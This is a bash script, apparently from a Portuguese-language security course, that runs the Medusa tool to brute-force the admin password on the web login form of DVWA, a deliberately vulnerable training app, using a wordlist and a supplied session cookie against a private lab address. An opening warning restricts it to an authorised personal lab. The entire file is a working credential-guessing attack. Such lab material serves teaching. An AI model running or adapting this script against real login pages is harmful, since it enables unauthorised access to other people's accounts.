#!/usr/bin/env bash
set -euo pipefail

# ------------------------------------------------------------------------------
# AVISO ÉTICO E LEGAL
# Este script é destinado exclusivamente a uso educacional em ambiente isolado,
# próprio e autorizado (laboratório de testes). É proibido executar contra
# sistemas de terceiros sem autorização formal e por escrito. O autor deste
# repositório não executou ataques na criação deste material; os resultados
# devem ser obtidos pelo aluno apenas em seu próprio laboratório.
# ------------------------------------------------------------------------------

SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
ROOT_DIR="$(dirname -- "$SCRIPT_DIR")"

ALVO="${ALVO:-192.168.56.101}"
ALVO_DVWA="${ALVO_DVWA:-$ALVO}"
WL="${WL:-$ROOT_DIR/wordlists/senhas_dvwa.txt}"
USUARIO="${USUARIO:-admin}"

: "${PHPSESSID:?PHPSESSID não definido. Exporte PHPSESSID com o valor da sessão DVWA autenticada (security=low).}"

[[ -r "$WL" ]] || { printf 'Erro: wordlist não encontrada ou ilegível: %s\n' "$WL" >&2; exit 1; }

printf 'Comando a ser executado:\n'
printf 'medusa -h %q -u %q -P %q -M web-form \\\n' "$ALVO_DVWA" "$USUARIO" "$WL"
printf '  -m FORM:dvwa/vulnerabilities/brute/ \\\n'
printf "  -m 'FORM-DATA:get?username=&password=&Login=Login' \\\\\n"
printf "  -m 'DENY-SIGNAL:Username and/or password incorrect.' \\\\\n"
printf '  -m %q \\\n' "CUSTOM-HEADER:Cookie: security=low; PHPSESSID=${PHPSESSID}"
printf '  -t 4 -F\n\n'

set +e
medusa -h "$ALVO_DVWA" -u "$USUARIO" -P "$WL" -M web-form \
  -m FORM:dvwa/vulnerabilities/brute/ \
  -m 'FORM-DATA:get?username=&password=&Login=Login' \
  -m 'DENY-SIGNAL:Username and/or password incorrect.' \
  -m "CUSTOM-HEADER:Cookie: security=low; PHPSESSID=${PHPSESSID}" \
  -t 4 -F
rc=$?
set -e

if [[ "$rc" -eq 0 ]]; then
  printf 'Medusa finalizado: credencial encontrada (veja a saída acima).\n'
else
  printf 'Medusa finalizado com código %d. Isso pode indicar que nenhuma credencial foi encontrada ou que ocorreu um erro de execução/rede. Verifique a saída acima.\n' "$rc" >&2
fi

exit "$rc"
